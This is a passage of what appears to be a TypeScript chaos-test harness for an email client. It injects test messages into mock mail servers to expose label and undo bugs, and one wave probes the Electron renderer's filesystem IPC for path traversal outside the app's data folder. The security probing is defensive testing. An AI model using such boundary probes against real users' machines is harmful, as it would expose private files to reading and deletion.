      remoteArchivedTrashUndoLabels,
      archivedTrashUndoVisibleInInboxUi: uiRes.archivedTrashUndoVisibleInInboxUi,
    });

    return `ok=${uiRes.ok} spam->trash->undo(clicked=${uiRes.spamTrashUndoClicked},db=${JSON.stringify(uiRes.sqliteSpamTrashUndoLabels)},remote=${JSON.stringify(remoteSpamTrashUndoLabels)},inInboxUi=${uiRes.spamTrashUndoVisibleInInboxUi}) trash->archive->undo(clicked=${uiRes.trashArchiveUndoClicked},db=${JSON.stringify(uiRes.sqliteTrashArchiveUndoLabels)},remote=${JSON.stringify(remoteTrashArchiveUndoLabels)},inInboxUi=${uiRes.trashArchiveUndoVisibleInInboxUi}) archived->trash->undo(clicked=${uiRes.archivedTrashUndoClicked},db=${JSON.stringify(uiRes.sqliteArchivedTrashUndoLabels)},remote=${JSON.stringify(remoteArchivedTrashUndoLabels)},inInboxUi=${uiRes.archivedTrashUndoVisibleInInboxUi})`;
  });
}

/**
 * Wave 100: Snooze Undo Inbox-Injection / Snooze-State Loss & Spam Mute Rescue Corruption.
 *
 * Targets three live UI flows on Gmail:
 * 1. Archived (non-Inbox) thread -> Snooze -> Undo (`unsnoozeThread` unconditionally injects INBOX).
 * 2. Snoozed thread -> Trash -> Undo (`trashThread` Undo drops SNOOZED / is_snoozed / snooze_until).
 * 3. Spam thread -> Mute (`handleToggleMute` calls `archiveThread`, stripping SPAM locally & remotely).
 */
async function runWave100UiSnoozeUndoAndSpamMuteCorruption(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 100: Live UI Snooze Undo & Spam Mute Corruption ===");
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  if (!gmailMb) {
    console.log("  [wave100] skipped: Gmail mailbox missing");
    return;
  }

  const ts = Date.now();
  const archivedSnoozeUndoSubject = `Wave100 Archived Snooze Undo ${ts}`;
  const snoozedTrashUndoSubject = `Wave100 Snoozed Trash Undo ${ts}`;
  const spamMuteSubject = `Wave100 Spam Mute Rescue ${ts}`;
  const auth = { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" };

  await safeAttack("wave100-inject", gmailMb.accountId, "inject-wave100-snooze-undo-and-spam-mute-threads", async () => {
    const injectWithTarget = async (
      subject: string,
      addLabels: string[],
      removeLabels: string[],
      offsetMs: number,
      idSuffix: string,
    ) => {
      const raw = buildMimeMessage({
        from: `Wave 100 Sender <wave100-${idSuffix}-${ts}@example.test>`,
        to: [gmailMb.email],
        subject,
        date: new Date(Date.now() - offsetMs),
        messageId: `<wave100-${idSuffix}-${ts}@example.test>`,
        textBody: `Wave 100 snooze undo & spam mute probe ${idSuffix} (${ts}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: gmailMb.providerKind,
        email: gmailMb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      if (addLabels.length > 0 || removeLabels.length > 0) {
        const listRes = (await (
          await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?includeSpamTrash=true&q=${encodeURIComponent(`subject:"${subject}"`)}`, {
            headers: auth,
          })
        ).json()) as { messages?: Array<{ id: string }> };
        for (const m of listRes.messages ?? []) {
          const modRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${m.id}/modify`, {
            method: "POST",
            headers: auth,
            body: JSON.stringify({ addLabelIds: addLabels, removeLabelIds: removeLabels }),
          });
          if (!modRes.ok) throw new Error(`Failed to modify ${m.id}: HTTP ${modRes.status}`);
        }
      }
    };

    await injectWithTarget(archivedSnoozeUndoSubject, [], ["INBOX"], 30_000, "archived-snooze-undo");
    await injectWithTarget(snoozedTrashUndoSubject, [], [], 20_000, "snoozed-trash-undo");
    await injectWithTarget(spamMuteSubject, ["SPAM"], ["INBOX"], 10_000, "spam-mute");

    return `injected=3 threads (1 Archived, 1 Inbox, 1 SPAM)`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  const fetchRemoteGmailLabels = async (subject: string): Promise<string[]> => {
    const listRes = (await (
      await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?includeSpamTrash=true&q=${encodeURIComponent(`subject:"${subject}"`)}`, {
        headers: auth,
      })
    ).json()) as { messages?: Array<{ id: string }> };
    const firstId = listRes.messages?.[0]?.id;
    if (!firstId) return [];
    const msgRes = (await (
      await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${firstId}?format=minimal`, {
        headers: auth,
      })
    ).json()) as { labelIds?: string[] };
    return [...(msgRes.labelIds ?? [])].sort();
  };

  await safeAttack("wave100-snooze-undo-and-spam-mute", gmailMb.accountId, "ui-snooze-undo-and-spam-mute", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      archivedSnoozeUndoClicked: boolean;
      sqliteArchivedSnoozeUndoLabels: string[];
      sqliteArchivedSnoozeUndoIsSnoozed: number | null;
      archivedSnoozeUndoVisibleInInboxUi: boolean;
      snoozedTrashUndoClicked: boolean;
      sqliteSnoozedTrashUndoLabels: string[];
      sqliteSnoozedTrashUndoIsSnoozed: number | null;
      sqliteSnoozedTrashUndoSnoozeUntil: number | null;
      snoozedTrashUndoVisibleInSnoozedUi: boolean;
      spamMuteClicked: boolean;
      sqliteSpamMuteLabels: string[];
      spamMuteVisibleInAllMailUi: boolean;
      spamMuteStillInSpamUi: boolean;
    }>(ep.adminUrl, "/fault/ui-wave100-snooze-undo-and-spam-mute", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      archivedSnoozeUndoSubject,
      snoozedTrashUndoSubject,
      spamMuteSubject,
    });

    const remoteSpamMuteLabels = await fetchRemoteGmailLabels(spamMuteSubject);

    await adminFault(ep.adminUrl, "/fault/record-ui-wave100-snooze-undo-and-spam-mute", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      archivedSnoozeUndoSubject,
      snoozedTrashUndoSubject,
      spamMuteSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      archivedSnoozeUndoClicked: uiRes.archivedSnoozeUndoClicked,
      sqliteArchivedSnoozeUndoLabels: uiRes.sqliteArchivedSnoozeUndoLabels,
      sqliteArchivedSnoozeUndoIsSnoozed: uiRes.sqliteArchivedSnoozeUndoIsSnoozed,
      archivedSnoozeUndoVisibleInInboxUi: uiRes.archivedSnoozeUndoVisibleInInboxUi,
      snoozedTrashUndoClicked: uiRes.snoozedTrashUndoClicked,
      sqliteSnoozedTrashUndoLabels: uiRes.sqliteSnoozedTrashUndoLabels,
      sqliteSnoozedTrashUndoIsSnoozed: uiRes.sqliteSnoozedTrashUndoIsSnoozed,
      sqliteSnoozedTrashUndoSnoozeUntil: uiRes.sqliteSnoozedTrashUndoSnoozeUntil,
      snoozedTrashUndoVisibleInSnoozedUi: uiRes.snoozedTrashUndoVisibleInSnoozedUi,
      spamMuteClicked: uiRes.spamMuteClicked,
      sqliteSpamMuteLabels: uiRes.sqliteSpamMuteLabels,
      remoteSpamMuteLabels,
      spamMuteVisibleInAllMailUi: uiRes.spamMuteVisibleInAllMailUi,
      spamMuteStillInSpamUi: uiRes.spamMuteStillInSpamUi,
    });

    return `ok=${uiRes.ok} archived->snooze->undo(clicked=${uiRes.archivedSnoozeUndoClicked},db=${JSON.stringify(uiRes.sqliteArchivedSnoozeUndoLabels)},isSnoozed=${uiRes.sqliteArchivedSnoozeUndoIsSnoozed},inInboxUi=${uiRes.archivedSnoozeUndoVisibleInInboxUi}) snoozed->trash->undo(clicked=${uiRes.snoozedTrashUndoClicked},db=${JSON.stringify(uiRes.sqliteSnoozedTrashUndoLabels)},isSnoozed=${uiRes.sqliteSnoozedTrashUndoIsSnoozed},snoozeUntil=${uiRes.sqliteSnoozedTrashUndoSnoozeUntil},inSnoozedUi=${uiRes.snoozedTrashUndoVisibleInSnoozedUi}) spam->mute(clicked=${uiRes.spamMuteClicked},db=${JSON.stringify(uiRes.sqliteSpamMuteLabels)},remote=${JSON.stringify(remoteSpamMuteLabels)},inSpamUi=${uiRes.spamMuteStillInSpamUi},inAllMailUi=${uiRes.spamMuteVisibleInAllMailUi})`;
  });
}

/**
 * Wave 101: Electron IPC `fs:*` Path Traversal & Arbitrary Filesystem Boundary Violation.
 *
 * Probes `window.supermail.fs.*` (`exists`, `readTextFile`, `readFile`, `writeTextFile`,
 * `writeFile`, `mkdir`, `remove`) from the live sandboxed Electron renderer against a
 * temporary sibling directory outside `app.getPath('userData')` (using both relative `../`
 * traversal and unapproved arbitrary absolute paths).
 */
async function runWave101ElectronFsIpcPathTraversal(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await safeAttack("wave101-electron-fs-ipc-path-traversal", "electron", "fs-ipc-userdata-boundary", async () => {
    const res = await adminFaultJson<{
      ok: boolean;
      error?: string | null;
      relExistsAllowed: boolean;
      absExistsAllowed: boolean;
      relReadTextLeaked: boolean;
      absReadTextLeaked: boolean;
      relReadBytesLeaked: boolean;
      absReadBytesLeaked: boolean;
      relWriteTextCreatedOutside: boolean;
      absWriteFileCreatedOutside: boolean;
      relMkdirCreatedOutside: boolean;
      relRemoveDeletedOutside: boolean;
      absRemoveDeletedOutside: boolean;
    }>(ep.adminUrl, "/fault/ui-wave101-electron-fs-ipc-path-traversal", {});

    await adminFault(ep.adminUrl, "/fault/record-ui-wave101-electron-fs-ipc-path-traversal", res);

    return `ok=${res.ok} relExists=${res.relExistsAllowed} absExists=${res.absExistsAllowed} relReadText=${res.relReadTextLeaked} absReadText=${res.absReadTextLeaked} relReadBytes=${res.relReadBytesLeaked} absReadBytes=${res.absReadBytesLeaked} relWriteText=${res.relWriteTextCreatedOutside} absWriteFile=${res.absWriteFileCreatedOutside} relMkdir=${res.relMkdirCreatedOutside} relRemove=${res.relRemoveDeletedOutside} absRemove=${res.absRemoveDeletedOutside}`;
  });
}

/**
 * Wave 102: Live UI Drag-and-Drop (`DndProvider.tsx` + `emailActions.ts`)
 * Snoozed-to-User-Label Blackhole & EWS Trash/Spam-to-Focused/Other Dual-Label Corruption.
 *
 * 1. Gmail Attack: Injects an INBOX message, snoozes it, creates a user label in Sidebar,
 *    navigates to Snoozed, and drags the snoozed thread onto the user label.
 *    Targets `DndProvider.tsx:107-109,158-165` + `emailActions.ts:360-365` (`case "removeLabel"`),
 *    which removes `'SNOOZED'` from `thread_labels` without clearing `threads.is_snoozed = 0` /
 *    `snooze_until = NULL` — blackholing the thread from both the destination label and All Mail
 *    while leaving the Snoozed sidebar badge permanently stuck.
 * 2. EWS Attack: Injects two EWS INBOX messages, moves one to Trash and one to Spam, then drags
 *    the trashed thread onto Sidebar "Focused" and the spammed thread onto Sidebar "Other".
 *    Targets `resolveLabelChange("focused", "trash")` & `resolveLabelChange("other", "spam")` in
 *    `DndProvider.tsx:64-71` + `emailActions.ts:344-359` (`case "addLabel"` for `"INBOX"`), which
 *    never strip `TRASH`/`SPAM` — trapping both threads in dual `TRASH+INBOX+FOCUSED` / `SPAM+INBOX`
 *    corruption invisible in Focused/Other.
 */
async function runWave102UiDndSnoozeAndEwsFolderCorruption(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 102: DndProvider Snoozed->Label Blackhole & EWS Trash/Spam->Focused/Other Corruption ===");
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  const ewsMb = manifest.mailboxes.find((m) => m.providerKind === "ews");
  if (!gmailMb || !ewsMb) return;

  const ts = Date.now();
  const gmailLabelName = `A_W102Lbl${String(ts).slice(-5)}`;
  const gmailSnoozeSubject = `[W102-Gmail-SnoozeToLabel-${ts}]`;
  const ewsTrashToFocusedSubject = `[W102-EWS-TrashToFocused-${ts}]`;
  const ewsSpamToOtherSubject = `[W102-EWS-SpamToOther-${ts}]`;

  await safeAttack("wave102-inject", gmailMb.accountId, "gmail-inject-wave102-snooze-to-label", async () => {
    const raw = [
      `From: Wave102 Gmail Sender <w102-gmail-${ts}@example.test>`,
      `To: ${gmailMb.email}`,
      `Subject: ${gmailSnoozeSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave102-gmail-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 102 Gmail snoozed-to-label drag test body.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "gmail",
      email: gmailMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return gmailSnoozeSubject;
  });

  await safeAttack("wave102-inject", ewsMb.accountId, "ews-inject-wave102-trash-to-focused", async () => {
    const raw = [
      `From: Wave102 EWS Trash Sender <w102-ews-trash-${ts}@example.test>`,
      `To: ${ewsMb.email}`,
      `Subject: ${ewsTrashToFocusedSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave102-ews-trash-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 102 EWS trash-to-focused drag test body.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "ews",
      email: ewsMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return ewsTrashToFocusedSubject;
  });

  await safeAttack("wave102-inject", ewsMb.accountId, "ews-inject-wave102-spam-to-other", async () => {
    const raw = [
      `From: Wave102 EWS Spam Sender <w102-ews-spam-${ts}@example.test>`,
      `To: ${ewsMb.email}`,
      `Subject: ${ewsSpamToOtherSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave102-ews-spam-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 102 EWS spam-to-other drag test body.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "ews",
      email: ewsMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return ewsSpamToOtherSubject;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave102-dnd-snooze-and-ews-folder", `${gmailMb.accountId}+${ewsMb.accountId}`, "ui-dnd-snooze-and-ews-folder-corruption", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string | null;
      gmailLabelCreated: boolean;
      gmailSnoozeDragPerformed: boolean;
      gmailSnoozedBadgeBefore: number;
      gmailSnoozedBadgeAfter: number;
      gmailSnoozeLabelsAfter: string[];
      gmailSnoozeIsSnoozedFlagAfter: number;
      gmailSnoozeUntilAfter: number | null;
      gmailVisibleInTargetLabelUi: boolean;
      gmailVisibleInAllMailUi: boolean;
      ewsTrashDragPerformed: boolean;
      ewsTrashLabelsAfter: string[];
      ewsTrashVisibleInFocusedUi: boolean;
      ewsSpamDragPerformed: boolean;
      ewsSpamLabelsAfter: string[];
      ewsSpamVisibleInOtherUi: boolean;
    }>(ep.adminUrl, "/fault/ui-wave102-dnd-snooze-and-ews-folder-corruption", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      gmailLabelName,
      gmailSnoozeSubject,
      ewsTrashToFocusedSubject,
      ewsSpamToOtherSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave102-dnd-snooze-and-ews-folder-corruption", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      gmailLabelName,
      gmailSnoozeSubject,
      ewsTrashToFocusedSubject,
      ewsSpamToOtherSubject,
      ...uiRes,
    });

    return `ok=${uiRes.ok} gmailSnooze->Label(drag=${uiRes.gmailSnoozeDragPerformed},labels=[${uiRes.gmailSnoozeLabelsAfter.join(",")}],isSnoozed=${uiRes.gmailSnoozeIsSnoozedFlagAfter},snoozeUntil=${uiRes.gmailSnoozeUntilAfter},inLabel=${uiRes.gmailVisibleInTargetLabelUi},inAllMail=${uiRes.gmailVisibleInAllMailUi},badge=${uiRes.gmailSnoozedBadgeBefore}->${uiRes.gmailSnoozedBadgeAfter}) ewsTrash->Focused(drag=${uiRes.ewsTrashDragPerformed},labels=[${uiRes.ewsTrashLabelsAfter.join(",")}],inFocused=${uiRes.ewsTrashVisibleInFocusedUi}) ewsSpam->Other(drag=${uiRes.ewsSpamDragPerformed},labels=[${uiRes.ewsSpamLabelsAfter.join(",")}],inOther=${uiRes.ewsSpamVisibleInOtherUi})`;
  });
}

/**
 * Wave 103: MSGraph & EWS Archived (Non-Inbox) Thread Trash -> Undo Remote Data-Loss Divergence.
 *
 * Targets `src/services/emailActions.ts:967-1006` (`trashThread()` Undo) +
 * `src/services/email/msgraphProvider.ts:264-277` (`removeLabel`) +
 * `src/services/email/ewsProvider.ts:272-293` (`removeLabel`).
 *
 * When a user trashes an archived (non-Inbox) thread on MSGraph or EWS and clicks "Undo"
 * on the "Moved to Trash" toast, `trashThread()` Undo computes `remoteLabelsToRestore = []`
 * and calls `provider.removeLabel(threadId, "TRASH")`, which is a silent no-op on both
 * MSGraph and EWS — leaving the message trapped in Deleted Items on the server and snapping
 * it back into TRASH on the very next sync.
 */
async function runWave103UiExchangeArchivedTrashUndo(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 103: MSGraph & EWS Archived Thread Trash -> Undo Remote Data-Loss Divergence ===");
  const ep = manifest.endpoints;
  const graphMb = manifest.mailboxes.find((m) => m.providerKind === "msgraph");
  const ewsMb = manifest.mailboxes.find((m) => m.providerKind === "ews");
  if (!graphMb || !ewsMb) return;

  const ts = Date.now();
  const graphSubject = `[W103-Graph-ArchivedTrashUndo-${ts}]`;
  const ewsSubject = `[W103-EWS-ArchivedTrashUndo-${ts}]`;

  await safeAttack("wave103-inject", graphMb.accountId, "msgraph-inject-wave103-archived-trash-undo", async () => {
    const raw = [
      `From: Wave103 Graph Sender <w103-graph-${ts}@example.test>`,
      `To: ${graphMb.email}`,
      `Subject: ${graphSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave103-graph-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 103 MSGraph archived thread trash-undo probe.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "msgraph",
      email: graphMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return graphSubject;
  });

  await safeAttack("wave103-inject", ewsMb.accountId, "ews-inject-wave103-archived-trash-undo", async () => {
    const raw = [
      `From: Wave103 EWS Sender <w103-ews-${ts}@example.test>`,
      `To: ${ewsMb.email}`,
      `Subject: ${ewsSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave103-ews-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 103 EWS archived thread trash-undo probe.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "ews",
      email: ewsMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return ewsSubject;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave103-exchange-archived-trash-undo", `${graphMb.accountId}+${ewsMb.accountId}`, "ui-exchange-archived-trash-undo", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string | null;
      graphArchivedOk: boolean;
      graphUndoClicked: boolean;
      graphLabelsAfterUndo: string[];
      ewsArchivedOk: boolean;
      ewsUndoClicked: boolean;
      ewsLabelsAfterUndo: string[];
    }>(ep.adminUrl, "/fault/ui-wave103-exchange-archived-trash-undo", {
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      graphSubject,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      ewsSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave103-exchange-archived-trash-undo", {
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      graphSubject,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      ewsSubject,
      ...uiRes,
    });

    return `ok=${uiRes.ok} graph(archived=${uiRes.graphArchivedOk},undo=${uiRes.graphUndoClicked},labelsAfterUndo=[${uiRes.graphLabelsAfterUndo.join(",")}]) ews(archived=${uiRes.ewsArchivedOk},undo=${uiRes.ewsUndoClicked},labelsAfterUndo=[${uiRes.ewsLabelsAfterUndo.join(",")}])`;
  });

  // Trigger a settle sync so any remote server divergence reconciles back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));
}

/**
 * Wave 104: DndProvider MSGraph & EWS Server-Side Archive Hijack on Drag-and-Drop.
 *
 * Targets `src/components/dnd/DndProvider.tsx:166-173` +
 * `src/services/email/msgraphProvider.ts:241-281` +
 * `src/services/email/ewsProvider.ts:241-297`.
 *
 * Dragging a thread from Trash -> Inbox (MSGraph), Inbox -> Custom Server Folder (MSGraph),
 * or Trash -> Focused (EWS) runs `addThreadLabel(target)` followed by `removeThreadLabel(source)`.
 * On Exchange providers (MSGraph & EWS), `removeLabel("TRASH" | "SPAM" | "INBOX")` moves the
 * message to `Archive` on the server — yanking the message out of its intended destination folder
 * into Archive!
 */
async function runWave104UiExchangeDndArchiveHijack(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 104: DndProvider MSGraph & EWS Server-Side Archive Hijack ===");
  const ep = manifest.endpoints;
  const graphMb = manifest.mailboxes.find((m) => m.providerKind === "msgraph");
  const ewsMb = manifest.mailboxes.find((m) => m.providerKind === "ews");
  if (!graphMb || !ewsMb) return;

  const ts = Date.now();
  const graphTrashToInboxSubject = `[W104-Graph-TrashToInbox-${ts}]`;
  const graphSpamToInboxSubject = `[W104-Graph-SpamToInbox-${ts}]`;
  const ewsTrashToFocusedSubject = `[W104-EWS-TrashToFocused-${ts}]`;

  await safeAttack("wave104-inject", graphMb.accountId, "msgraph-inject-wave104-trash-to-inbox", async () => {
    const raw = [
      `From: Wave104 Graph Trash Sender <w104-graph-trash-${ts}@example.test>`,
      `To: ${graphMb.email}`,
      `Subject: ${graphTrashToInboxSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave104-graph-trash-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 104 MSGraph Trash->Inbox drag-and-drop archive hijack probe.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "msgraph",
      email: graphMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return graphTrashToInboxSubject;
  });

  await safeAttack("wave104-inject", graphMb.accountId, "msgraph-inject-wave104-spam-to-inbox", async () => {
    const raw = [
      `From: Wave104 Graph Spam Sender <w104-graph-spam-${ts}@example.test>`,
      `To: ${graphMb.email}`,
      `Subject: ${graphSpamToInboxSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave104-graph-spam-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 104 MSGraph Spam->Inbox drag-and-drop archive hijack probe.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "msgraph",
      email: graphMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return graphSpamToInboxSubject;
  });

  await safeAttack("wave104-inject", ewsMb.accountId, "ews-inject-wave104-trash-to-focused", async () => {
    const raw = [
      `From: Wave104 EWS Trash Sender <w104-ews-trash-${ts}@example.test>`,
      `To: ${ewsMb.email}`,
      `Subject: ${ewsTrashToFocusedSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave104-ews-trash-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 104 EWS Trash->Focused drag-and-drop archive hijack probe.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "ews",
      email: ewsMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return ewsTrashToFocusedSubject;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave104-exchange-dnd-archive-hijack", `${graphMb.accountId}+${ewsMb.accountId}`, "ui-exchange-dnd-archive-hijack", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string | null;
      graphTrashDragOk: boolean;
      graphTrashLabelsAfterDrag: string[];
      graphSpamDragOk: boolean;
      graphSpamLabelsAfterDrag: string[];
      ewsTrashDragOk: boolean;
      ewsTrashLabelsAfterDrag: string[];
    }>(ep.adminUrl, "/fault/ui-wave104-exchange-dnd-archive-hijack", {
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      graphTrashToInboxSubject,
      graphSpamToInboxSubject,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      ewsTrashToFocusedSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave104-exchange-dnd-archive-hijack", {
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      graphTrashToInboxSubject,
      graphSpamToInboxSubject,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      ewsTrashToFocusedSubject,
      ...uiRes,
    });

    return `ok=${uiRes.ok} graphTrash->Inbox(drag=${uiRes.graphTrashDragOk},labels=[${uiRes.graphTrashLabelsAfterDrag.join(",")}]) graphSpam->Inbox(drag=${uiRes.graphSpamDragOk},labels=[${uiRes.graphSpamLabelsAfterDrag.join(",")}]) ewsTrash->Focused(drag=${uiRes.ewsTrashDragOk},labels=[${uiRes.ewsTrashLabelsAfterDrag.join(",")}])`;
  });

  // Trigger a settle sync so remote server Archive hijack reconciles back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));
}

/**
 * Wave 105: ActionBar Unsubscribe on Spam & Trash Threads Strips SPAM/TRASH & Resurrects to All Mail.
 *
 * Targets `src/components/email/ActionBar.tsx:250-266` (`handleUnsubscribe`),
 * `src/services/emailActions.ts:213-222` (`archive` local DB update), and
 * `src/services/email/gmailProvider.ts:154-156` (`archive` removes `["INBOX", "TRASH", "SPAM"]`).
 *
 * Clicking `ActionBar`'s Unsubscribe button on a Spam or Trash newsletter with a `List-Unsubscribe`
 * header executes `executeUnsubscribe()` and then unconditionally calls `archiveThread()`, stripping
 * `SPAM`/`TRASH` locally and on the remote server and resurrecting Spam/Trash mail into All Mail!
 */
async function runWave105UiSpamTrashUnsubscribeArchiveHijack(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 105: ActionBar Unsubscribe Spam/Trash Resurrection ===");
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  const imapMb = manifest.mailboxes.find((m) => m.providerKind === "imap");
  if (!gmailMb || !imapMb) return;

  const ts = Date.now();
  const gmailSpamSubject = `[W105-Gmail-Spam-Unsub-${ts}]`;
  const gmailTrashSubject = `[W105-Gmail-Trash-Unsub-${ts}]`;
  const imapSpamSubject = `[W105-IMAP-Spam-Unsub-${ts}]`;

  await safeAttack("wave105-inject", gmailMb.accountId, "gmail-inject-wave105-spam-unsub", async () => {
    const raw = [
      `From: Wave105 Spam Newsletter <w105-spam-${ts}@promo.example>`,
      `To: ${gmailMb.email}`,
      `Subject: ${gmailSpamSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave105-gmail-spam-${ts}@promo.example>`,
      `List-Unsubscribe: <mailto:unsub-w105-spam-${ts}@promo.example?subject=unsubscribe>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 105 Gmail Spam Unsubscribe archive hijack probe.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "gmail",
      email: gmailMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return gmailSpamSubject;
  });

  await safeAttack("wave105-inject", gmailMb.accountId, "gmail-inject-wave105-trash-unsub", async () => {
    const raw = [
      `From: Wave105 Trash Newsletter <w105-trash-${ts}@promo.example>`,
      `To: ${gmailMb.email}`,
      `Subject: ${gmailTrashSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave105-gmail-trash-${ts}@promo.example>`,
      `List-Unsubscribe: <mailto:unsub-w105-trash-${ts}@promo.example?subject=unsubscribe>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 105 Gmail Trash Unsubscribe archive hijack probe.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "gmail",
      email: gmailMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return gmailTrashSubject;
  });

  await safeAttack("wave105-inject", imapMb.accountId, "imap-inject-wave105-spam-unsub", async () => {
    const raw = [
      `From: Wave105 IMAP Spam Newsletter <w105-imap-spam-${ts}@promo.example>`,
      `To: ${imapMb.email}`,
      `Subject: ${imapSpamSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave105-imap-spam-${ts}@promo.example>`,
